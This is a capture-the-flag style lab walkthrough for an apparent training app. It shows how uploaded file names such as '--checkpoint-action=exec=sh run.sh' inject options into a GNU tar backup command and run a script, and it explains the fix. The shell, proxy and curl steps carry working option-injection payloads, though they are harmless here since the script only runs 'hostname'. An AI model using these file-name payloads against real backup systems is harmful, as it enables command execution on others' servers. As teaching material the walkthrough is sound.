# Walkthrough — Backup management: file names that become tar options

**Account:** `marcus.chen` (Operator) · **Feature:** Files, Backups · **Worker:** `backup-agent-01` (Debian, GNU tar 1.35, no shell)

## 1. Understand the backup

1. Open **Backups**. The **Operations share** backup set archives the library folder *Operations*. Run it
   once with **Run backup now**. A `.tar.gz` archive appears with its size and file count. Download it
   and list it (`tar -tzf`) to see the plain file names.
2. The backup agent copies every file of the folder into a staging directory, then runs:

   ```python
   names = sorted(os.listdir(staging))
   ctx.run(["tar", "-czf", archive, *names], cwd=staging)
   ```

   There is no shell. But GNU tar reads **any** argument that begins with `--` as an option, wherever
   it appears.

## 2. Two tar options that run a command

- `--checkpoint=1` makes tar emit a checkpoint after every record.
- `--checkpoint-action=exec=COMMAND` runs `COMMAND` through `/bin/sh -c` at each checkpoint.

So you need three files in the Operations folder:

| File name | Content |
|---|---|
| `--checkpoint=1` | anything (for example `x`) |
| `--checkpoint-action=exec=sh run.sh` | anything |
| `run.sh` | `hostname` |

## 3. Upload the files

Browsers use local file names, so create the files locally or change the multipart name in a proxy.

**Linux/macOS shell** (note the `--` so *your* tools do not treat the names as options):

```bash
mkdir payload && cd payload
printf 'x' > ./--checkpoint=1
printf 'x' > './--checkpoint-action=exec=sh run.sh'
printf 'hostname\n' > run.sh
```

Upload all three files into **Files → Operations** (select the folder in the upload form).

**Proxy (Burp/ZAP):** upload any file and change the part header, for example:

```
Content-Disposition: form-data; name="file"; filename="--checkpoint-action=exec=sh run.sh"
```

**curl** (copy your NexaOps session cookie and the page's `csrf_token` value from the browser):

```bash
curl -b 'session=…' -F csrf_token=… -F folder=Operations \
     -F 'file=@run.sh;filename=--checkpoint=1' http://localhost:8480/files/upload
```

Repeat with `filename=--checkpoint-action=exec=sh run.sh` and `filename=run.sh`.

## 4. Run the backup

4. Back on **Backups**, run the **Operations share** set again.
5. tar sorts nothing itself. It sees `--checkpoint-action=exec=sh run.sh` and `--checkpoint=1` as options,
   archives the remaining files, and at the first checkpoint runs `sh run.sh`, which runs `hostname`.
   The backup completes normally. The lab is solved.

## How completion is detected

`hostname` is an audit wrapper on the backup agent. The lab is solved when it runs during a `backup.run`
operation in vulnerable mode.

## Try it in secure mode

Switch to **Secure** and run the backup again. NexaOps reports that the dash-prefixed names are not
allowed in a backup. Remove them (or reset the lab) and the backup succeeds. It is built with Python's
`tarfile`, and every member is stored as `./name`.

## Why the fix works

- `tarfile` does not parse options at all, so names are only names.
- The CLI equivalent is to end option parsing and anchor names: `tar -czf out.tgz -- ./--checkpoint=1 …`.
  After `--`, nothing is an option, and with a `./` prefix no argument can start with `-`.
- Upload handling should store files under server-generated names in the first place.
